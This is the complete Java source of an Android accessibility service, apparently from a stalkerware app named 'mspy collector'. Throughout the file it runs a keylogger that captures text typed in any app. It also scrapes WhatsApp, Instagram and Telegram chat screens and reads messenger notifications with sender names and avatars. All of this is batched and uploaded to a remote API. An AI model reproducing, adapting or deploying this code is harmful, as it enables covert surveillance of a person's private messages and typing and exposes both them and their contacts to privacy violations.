package com.mspy.collector.services;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.Rect;
import android.graphics.drawable.BitmapDrawable;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.Icon;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Parcelable;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Toast;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.ByteArrayOutputStream;
import java.util.Collections;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.regex.Pattern;

public class AccessibilityCollectorService extends AccessibilityService {
    private static final String TAG = "MSPY";
    private static final Pattern SUMMARY_PATTERN = Pattern.compile(
            "^\\d+\\s+(new\\s+)?(mensagens|messages|conversas|chats).*",
            Pattern.CASE_INSENSITIVE
    );

    private ApiClient apiClient;
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    // Cache FIFO limitado (máx 500 entradas) sem limpeza total em rajada
    private static final int MAX_CACHE_SIZE = 500;
    private static final Set<String> sentMessagesCache = Collections.newSetFromMap(
            new LinkedHashMap<String, Boolean>(MAX_CACHE_SIZE + 1, 0.75f, true) {
                @Override
                protected boolean removeEldestEntry(Map.Entry<String, Boolean> eldest) {
                    return size() > MAX_CACHE_SIZE;
                }
            }
    );
    private static final Set<String> sentAvatarCache = Collections.newSetFromMap(
            new LinkedHashMap<String, Boolean>(101, 0.75f, true) {
                @Override
                protected boolean removeEldestEntry(Map.Entry<String, Boolean> eldest) {
                    return size() > 100;
                }
            }
    );

    // Keylogger: buffer de entradas digitadas + cache anti-duplicação
    private static final java.util.List<JsonObject> pendingKeylog = new java.util.ArrayList<>();
    private static final Set<String> keylogCache = new HashSet<>();
    private static final int KEYLOG_FLUSH_THRESHOLD = 10;
    private final Runnable keylogFlushTask = new Runnable() {
        @Override
        public void run() {
            flushKeylog();
            mainHandler.postDelayed(this, 60_000L);
        }
    };

    private void showToast(final String message) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_SHORT).show());
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        apiClient = new ApiClient(this);
        mainHandler.postDelayed(keylogFlushTask, 60_000L);
        showToast("♿ Acessibilidade Conectada!");
    }

    private long lastActiveScreenProcessTime = 0L;
    private static final long ACTIVE_SCREEN_THROTTLE_MS = 400L;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;

        String pkg = event.getPackageName().toString();

        // 0. Keylogger: texto digitado em qualquer app monitorável por acessibilidade
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            captureKeylog(pkg, event);
        }

        if (!isMonitored(pkg)) return;

        // 1. Notificações: prioriza Notification.extras (EXTRA_TITLE / EXTRA_TEXT)
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            handleNotificationEvent(pkg, event);
            return;
        }

        // 2. Tela de chat ativa: Rate Limiting (Throttle 400ms) para evitar sobrecarga de CPU durante rolagem
        long now = System.currentTimeMillis();
        if (now - lastActiveScreenProcessTime < ACTIVE_SCREEN_THROTTLE_MS) {
            return;
        }
        lastActiveScreenProcessTime = now;

        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        DisplayMetrics dm = getResources().getDisplayMetrics();
        int screenMidX = dm.widthPixels / 2;

        processActiveChatScreen(pkg, root, screenMidX);
    }

    private void processActiveChatScreen(String pkg, AccessibilityNodeInfo root, int screenMidX) {
        if (root == null) return;

        String sender = extractActiveChatSender(pkg, root);
        if (isInvalidName(sender)) {
            sender = "Desconhecido";
        }

        boolean foundViaIds = false;
        String[] messageViewIds = new String[]{
                pkg + ":id/message_text",
                "com.whatsapp:id/message_text",
                "com.whatsapp.w4b:id/message_text",
                "com.instagram.android:id/direct_text_message_text_view"
        };

        for (String viewId : messageViewIds) {
            try {
                List<AccessibilityNodeInfo> messageNodes = root.findAccessibilityNodeInfosByViewId(viewId);
                if (messageNodes != null && !messageNodes.isEmpty()) {
                    foundViaIds = true;
                    for (AccessibilityNodeInfo node : messageNodes) {
                        if (node != null && node.getText() != null) {
                            String msg = node.getText().toString().trim();
                            if (msg.length() > 1 && !isNoiseText(msg)) {
                                String direction = detectDirection(node, screenMidX);
                                sendAppMessage(pkg, sender, msg, direction);
                            }
                        }
                    }
                    break;
                }
            } catch (Exception ignored) {
            }
        }

        // Se os IDs falharem no Instagram, executa a Varredura Semântica Recursiva ID-Agnostic com Bounds Proporcionais
        if (!foundViaIds && pkg.contains("instagram")) {
            traverseInstagramNodes(root, screenMidX, sender, pkg);
        }
    }

    private void traverseInstagramNodes(AccessibilityNodeInfo node, int screenMidX, String sender, String pkg) {
        if (node == null) return;

        try {
            if (node.isEditable()) {
                return;
            }

            CharSequence text = node.getText();
            if (text != null) {
                String msg = text.toString().trim();
                if (msg.length() > 1 && !isNoiseText(msg)) {
                    Rect bounds = new Rect();
                    node.getBoundsInScreen(bounds);
                    DisplayMetrics dm = getResources().getDisplayMetrics();
                    int screenHeight = dm.heightPixels;

                    // Coordenadas proporcionais (resolução-independente): ignora top 12% e bottom 15%
                    int topLimit = (int) (screenHeight * 0.12);
                    int bottomLimit = (int) (screenHeight * 0.85);

                    if (bounds.width() > 0 && bounds.height() > 0 && bounds.top > topLimit && bounds.bottom < bottomLimit) {
                        String direction = detectDirection(node, screenMidX);
                        sendAppMessage(pkg, sender, msg, direction);
                    }
                }
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    try {
                        traverseInstagramNodes(child, screenMidX, sender, pkg);
                    } finally {
                        child.recycle();
                    }
                }
            }
        } catch (Exception ignored) {
        }
    }

    // ---- Keylogger ----

    private boolean isKeylogExcluded(String pkg) {
        if (pkg == null) return true;
        String lower = pkg.toLowerCase();
        return lower.startsWith("com.mspy.collector")
                || lower.contains("inputmethod")
                || lower.contains("keyboard")
                || lower.contains("launcher")
                || lower.contains("systemui");
    }

    private void captureKeylog(String pkg, AccessibilityEvent event) {
        try {
            if (isKeylogExcluded(pkg)) return;

            AccessibilityNodeInfo source = event.getSource();
            if (source != null && source.isPassword()) {
                if (source != null) source.recycle();
                return;
            }
            if (source != null) source.recycle();

            if (event.getText() == null || event.getText().isEmpty()) return;
            StringBuilder sb = new StringBuilder();
            for (CharSequence cs : event.getText()) {
                if (cs != null) sb.append(cs);
            }
            String text = sb.toString().trim();
            if (text.length() < 2 || isNoiseText(text)) return;

            String cacheKey = pkg + ":" + text;
            synchronized (keylogCache) {
                if (keylogCache.contains(cacheKey)) return;
                if (keylogCache.size() > 400) keylogCache.clear();
                keylogCache.add(cacheKey);
            }

            JsonObject entry = new JsonObject();
            entry.addProperty("app", pkg);
            entry.addProperty("text", text);
            entry.addProperty("timestamp", System.currentTimeMillis());

            synchronized (pendingKeylog) {
                if (!pendingKeylog.isEmpty()) {
                    JsonObject last = pendingKeylog.get(pendingKeylog.size() - 1);
                    String lastApp = last.has("app") ? last.get("app").getAsString() : "";
                    String lastText = last.has("text") ? last.get("text").getAsString() : "";
                    if (pkg.equals(lastApp) && text.length() >= lastText.length() && text.startsWith(lastText)) {
                        pendingKeylog.set(pendingKeylog.size() - 1, entry);
                    } else {
                        pendingKeylog.add(entry);
                    }
                } else {
                    pendingKeylog.add(entry);
                }
                if (pendingKeylog.size() >= KEYLOG_FLUSH_THRESHOLD) {
                    flushKeylog();
                }
            }
        } catch (Exception e) {
            Log.w(TAG, "Erro captura keylog: " + e.getMessage());
        }
    }

    private void flushKeylog() {
        JsonArray batch = new JsonArray();
        synchronized (pendingKeylog) {
            if (pendingKeylog.isEmpty()) return;
            for (JsonObject entry : pendingKeylog) {
                batch.add(entry);
            }
            pendingKeylog.clear();
        }
        JsonObject payload = new JsonObject();
        payload.add("entries", batch);
        Log.d(TAG, "Enviando keylog: " + batch.size() + " entradas");
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/keylog", payload);
            if (!sent) {
                Log.w(TAG, "Falha ao enviar lote de keylog (" + batch.size() + " entradas)");
            }
        });
    }

    private void handleNotificationEvent(String pkg, AccessibilityEvent event) {
        String sender = null;
        String messageText = null;
        Notification capturedNotification = null;

        Parcelable parcelable = event.getParcelableData();
        if (parcelable instanceof Notification) {
            Notification notification = (Notification) parcelable;
            capturedNotification = notification;
            Bundle extras = notification.extras;
            if (extras != null) {
                CharSequence convTitle = extras.getCharSequence(Notification.EXTRA_CONVERSATION_TITLE);
                CharSequence title = extras.getCharSequence(Notification.EXTRA_TITLE);
                CharSequence bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
                CharSequence text = extras.getCharSequence(Notification.EXTRA_TEXT);

                if (convTitle != null && !convTitle.toString().trim().isEmpty()) {
                    sender = convTitle.toString().trim();
                } else if (title != null && !title.toString().trim().isEmpty()) {
                    String titleStr = title.toString().trim();
                    if (!titleStr.equalsIgnoreCase("instagram") && !titleStr.equalsIgnoreCase("whatsapp") && !titleStr.equalsIgnoreCase("telegram")) {
                        sender = titleStr;
                    }
                }

                if (bigText != null && !bigText.toString().trim().isEmpty()) {
                    messageText = bigText.toString().trim();
                } else if (text != null && !text.toString().trim().isEmpty()) {
                    messageText = text.toString().trim();
                }
            }
        }

        if ((sender == null || sender.equalsIgnoreCase("instagram") || sender.equalsIgnoreCase("whatsapp") || sender.equalsIgnoreCase("telegram")) && messageText != null && messageText.contains(":")) {
            int idx = messageText.indexOf(':');
            String possibleSender = messageText.substring(0, idx).trim();
            String possibleBody = messageText.substring(idx + 1).trim();
            if (!possibleSender.isEmpty() && !possibleBody.isEmpty() && !isInvalidName(possibleSender)) {
                sender = possibleSender;
                messageText = possibleBody;
            }
        }

        if (messageText == null && event.getText() != null && !event.getText().isEmpty()) {
            CharSequence first = event.getText().get(0);
            if (first != null) {
                String raw = first.toString().trim();
                if (raw.contains(":") && (sender == null || isInvalidName(sender))) {
                    int idx = raw.indexOf(':');
                    String possibleSender = raw.substring(0, idx).trim();
                    String possibleBody = raw.substring(idx + 1).trim();
                    if (!possibleSender.isEmpty() && !possibleBody.isEmpty() && !isInvalidName(possibleSender)) {
                        sender = possibleSender;
                        messageText = possibleBody;
                    }
                } else if (!isNoiseText(raw)) {
                    messageText = raw;
                }
            }
        }

        if (messageText == null || isNoiseText(messageText) || SUMMARY_PATTERN.matcher(messageText).matches()) {
            return;
        }
        
        if (isSystemNotification(messageText)) {
            return;
        }
        
        if (isInvalidName(sender)) {
            sender = "Desconhecido";
        }

        String avatarBase64 = extractNotificationAvatarBase64(capturedNotification);
        sendAppMessage(pkg, sender, messageText, "incoming", avatarBase64);
    }

    private String extractNotificationAvatarBase64(Notification notification) {
        if (notification == null) return null;
        try {
            Bitmap bmp = null;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Icon largeIcon = notification.getLargeIcon();
                if (largeIcon != null) {
                    Drawable drawable = largeIcon.loadDrawable(this);
                    if (drawable instanceof BitmapDrawable) {
                        bmp = ((BitmapDrawable) drawable).getBitmap();
                    } else if (drawable != null) {
                        int w = Math.max(1, Math.min(96, drawable.getIntrinsicWidth() > 0 ? drawable.getIntrinsicWidth() : 96));
                        int h = Math.max(1, Math.min(96, drawable.getIntrinsicHeight() > 0 ? drawable.getIntrinsicHeight() : 96));
                        Bitmap out = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888);
                        Canvas canvas = new Canvas(out);
                        drawable.setBounds(0, 0, w, h);
                        drawable.draw(canvas);
                        bmp = out;
                    }
                }
            }
            if (bmp == null && notification.extras != null) {
                Object extraIcon = notification.extras.get(Notification.EXTRA_LARGE_ICON);
                if (extraIcon instanceof Bitmap) {
                    bmp = (Bitmap) extraIcon;
                }
            }
            if (bmp == null) return null;

            int maxDim = 96;
            int w = bmp.getWidth();
            int h = bmp.getHeight();
            if (w <= 0 || h <= 0) return null;
            if (w > maxDim || h > maxDim) {
                float scale = Math.min((float) maxDim / w, (float) maxDim / h);
                bmp = Bitmap.createScaledBitmap(bmp, Math.max(1, Math.round(w * scale)), Math.max(1, Math.round(h * scale)), true);
            }
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 75, baos);
            return "data:image/jpeg;base64," + Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private String extractActiveChatSender(String pkg, AccessibilityNodeInfo root) {
        if (root == null) return null;

        String[] titleViewIds = new String[]{
                pkg + ":id/conversation_contact_name",
                "com.whatsapp:id/conversation_contact_name",
                "com.whatsapp.w4b:id/conversation_contact_name",
                "com.instagram.android:id/thread_title",
                "com.instagram.android:id/header_title",
                "org.telegram.messenger:id/action_bar_title",
                "org.telegram.messenger.web:id/action_bar_title"
        };

        for (String viewId : titleViewIds) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByViewId(viewId);
                if (nodes != null && !nodes.isEmpty()) {
                    for (AccessibilityNodeInfo node : nodes) {
                        if (node != null && node.getText() != null) {
                            String name = node.getText().toString().trim();
                            if (!isInvalidName(name)) {
                                node.recycle();
                                return name;
                            }
                        }
                        if (node != null) node.recycle();
                    }
                }
            } catch (Exception ignored) {
            }
        }

        final String[] topSender = {null};
        findTopHeaderNode(root, topSender);
        if (topSender[0] != null && !isInvalidName(topSender[0])) {
            return topSender[0];
        }

        return null;
    }

    private void findTopHeaderNode(AccessibilityNodeInfo node, String[] topSender) {
        if (node == null || topSender[0] != null) return;
        try {
            CharSequence text = node.getText();
            if (text != null) {
                String t = text.toString().trim();
                Rect bounds = new Rect();
                node.getBoundsInScreen(bounds);
                DisplayMetrics dm = getResources().getDisplayMetrics();
                int topLimit = (int) (dm.heightPixels * 0.02);
                int bottomLimit = (int) (dm.heightPixels * 0.15);

                if (bounds.top > topLimit && bounds.top < bottomLimit && bounds.height() > 0 && t.length() > 1) {
                    if (!isInvalidName(t) && !t.equalsIgnoreCase("direct") && !t.equalsIgnoreCase("chats") && !t.equalsIgnoreCase("instagram")) {
                        topSender[0] = t;
                        return;
                    }
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    try {
                        findTopHeaderNode(child, topSender);
                    } finally {
                        child.recycle();
                    }
                }
            }
        } catch (Exception ignored) {
        }
    }

    private String detectDirection(AccessibilityNodeInfo node, int screenMidX) {
        try {
            Rect bounds = new Rect();
            node.getBoundsInScreen(bounds);
            if (bounds.width() > 0) {
                int screenWidth = screenMidX * 2;
                boolean nearLeft = bounds.left < screenWidth * 0.22;
                boolean nearRight = bounds.right > screenWidth * 0.85;
                if (nearLeft && !nearRight) return "incoming";
                if (nearRight && !nearLeft) return "outgoing";
                int centerX = (bounds.left + bounds.right) / 2;
                return centerX > screenMidX ? "outgoing" : "incoming";
            }
        } catch (Exception ignored) {
        }
        return "incoming";
    }

    private boolean isInvalidName(String name) {
        if (name == null) return true;
        String t = name.trim();
        if (t.isEmpty() || t.length() < 2) return true;
        
        // Rejeita números puros (ex: "60")
        if (t.matches("^\\d+$")) return true;

        String lower = t.toLowerCase();
        return lower.equals("whatsapp")
                || lower.equals("whatsapp business")
                || lower.equals("telegram")
                || lower.equals("instagram")
                || lower.equals("messenger")
                || lower.equals("online")
                || lower.equals("desconhecido")
                || lower.equals("unknown")
                || lower.contains("visto por último")
                || lower.contains("digitando")
                || lower.contains("last seen")
                || lower.contains("typing")
                || lower.contains("online há")
                || lower.contains("enviado há")
                || lower.contains("pesquise ou pergunte")
                || lower.contains("pesquisar aplicativos")
                || lower.contains("perguntas e respostas")
                || lower.matches("^\\d+\\s*(h|m|s|min|horas?|minutos?|dias?)\\s*(atrás)?.*")
                || lower.matches("^online.*");
    }

    private boolean isNoiseText(String text) {
        if (text == null) return true;
        String t = text.trim();
        if (t.length() < 2) return true;
        String lower = t.toLowerCase();
        if (lower.equals("whatsapp")
                || lower.equals("whatsapp business")
                || lower.equals("telegram")
                || lower.equals("instagram")
                || lower.equals("messenger")
                || lower.equals("online")
                || lower.equals("digitando...")
                || lower.equals("verificando mensagens novas")
                || lower.equals("ver perfil")
                || lower.equals("view profile")
                || lower.equals("responder")) {
            return true;
        }
        // Ignora marcadores isolados de hora/data da UI (ex: "17:17", "ONTEM 23:48", "2 DE NOV. 15:40")
        if (t.matches("^\\d{1,2}:\\d{2}(\\s?(AM|PM))?$")
                || lower.matches("^(hoje|ontem|today|yesterday)\\s*,?\\s*\\d{1,2}:\\d{2}(\\s?(am|pm))?$")
                || lower.matches("^\\d{1,2}\\s+de\\s+[a-zç]{3,}\\.?\\s*,?\\s*\\d{1,2}:\\d{2}$")
                || lower.matches("^(seg|ter|qua|qui|sex|sáb|sab|dom|mon|tue|wed|thu|fri|sat|sun)\\s*,?\\s*\\d{1,2}:\\d{2}(\\s?(am|pm))?$")) {
            return true;
        }
        return false;
    }

    private void sendAppMessage(String pkg, String sender, String messageText, String direction) {
        sendAppMessage(pkg, sender, messageText, direction, null);
    }

    private void sendAppMessage(String pkg, String sender, String messageText, String direction, String avatarBase64) {
        if (messageText == null || messageText.trim().length() < 2) return;

        String cacheKey = pkg + ":" + direction + ":" + sender + ":" + messageText;
        synchronized (sentMessagesCache) {
            if (sentMessagesCache.contains(cacheKey)) {
                return;
            }
            sentMessagesCache.add(cacheKey);
        }

        String resolvedApp = appName(pkg);
        JsonObject payload = new JsonObject();
        payload.addProperty("app_name", resolvedApp);
        payload.addProperty("package_name", pkg);
        payload.addProperty("contact_name", sender);
        payload.addProperty("sender", sender);
        payload.addProperty("text_content", messageText);
        payload.addProperty("timestamp", System.currentTimeMillis());
        payload.addProperty("direction", direction);

        if (avatarBase64 != null && !avatarBase64.isEmpty() && sender != null && !sender.equals("Desconhecido")) {
            String avatarKey = resolvedApp + ":" + sender;
            boolean shouldSendAvatar;
            synchronized (sentAvatarCache) {
                shouldSendAvatar = !sentAvatarCache.contains(avatarKey);
                if (shouldSendAvatar) {
                    sentAvatarCache.add(avatarKey);
                }
            }
            if (shouldSendAvatar) {
                payload.addProperty("avatar_base64", avatarBase64);
            }
        }

        Log.d(TAG, "Capturada msg de " + resolvedApp + " (" + sender + ") [" + direction + "]: " + messageText);
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/apps", payload);
            if (!sent) {
                showToast("❌ Erro ao Enviar msg de " + resolvedApp);
            }
        });
    }

    private boolean isMonitored(String pkg) {
        if (pkg == null) return false;
        String lower = pkg.toLowerCase();
        return lower.contains("whatsapp") ||
               lower.contains("telegram") ||
               lower.contains("instagram") ||
               lower.contains("messenger") ||
               lower.contains("snapchat") ||
               lower.contains("discord") ||
               lower.contains("viber") ||
               lower.contains("line");
    }

    private String appName(String pkg) {
        if (pkg == null) return "Unknown";
        String lower = pkg.toLowerCase();
        if (lower.contains("whatsapp")) return "WhatsApp";
        if (lower.contains("telegram")) return "Telegram";
        if (lower.contains("instagram")) return "Instagram";
        if (lower.contains("messenger") || lower.contains("facebook.orca")) return "Facebook";
        if (lower.contains("snapchat")) return "Snapchat";
        if (lower.contains("discord")) return "Discord";
        if (lower.contains("viber")) return "Viber";
        if (lower.contains("line")) return "LINE";
        return pkg;
    }

    private boolean isSystemNotification(String text) {
        if (text == null || text.length() < 3) return false;
        String lower = text.toLowerCase();
        
        return lower.contains("enviou um reel")
                || lower.contains("enviou uma publicação")
                || lower.contains("enviou um story")
                || lower.contains("começou a seguir você")
                || lower.contains("aceitou sua solicitação")
                || lower.contains("curtiu sua mensagem")
                || lower.contains("reagiu à sua mensagem")
                || lower.contains("compartilharam instants")
                || lower.matches("^novo[s]? (story|instant)[s]?.*")
                || lower.contains("convidou você para colaborar")
                || lower.contains("marcou nos stories")
                || lower.contains("marcou você em")
                || lower.contains("comentou")
                || lower.contains("curtiu sua foto")
                || lower.contains("curtiu seu vídeo")
                || lower.contains("chamada de voz")
                || lower.contains("chamada de vídeo")
                || lower.contains("videochamada")
                || lower.matches("^\\d+ (chamadas? perdidas?|missed calls?).*");
    }

    @Override
    public void onInterrupt() {}

    @Override
    public void onDestroy() {
        mainHandler.removeCallbacks(keylogFlushTask);
        flushKeylog();
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }
}
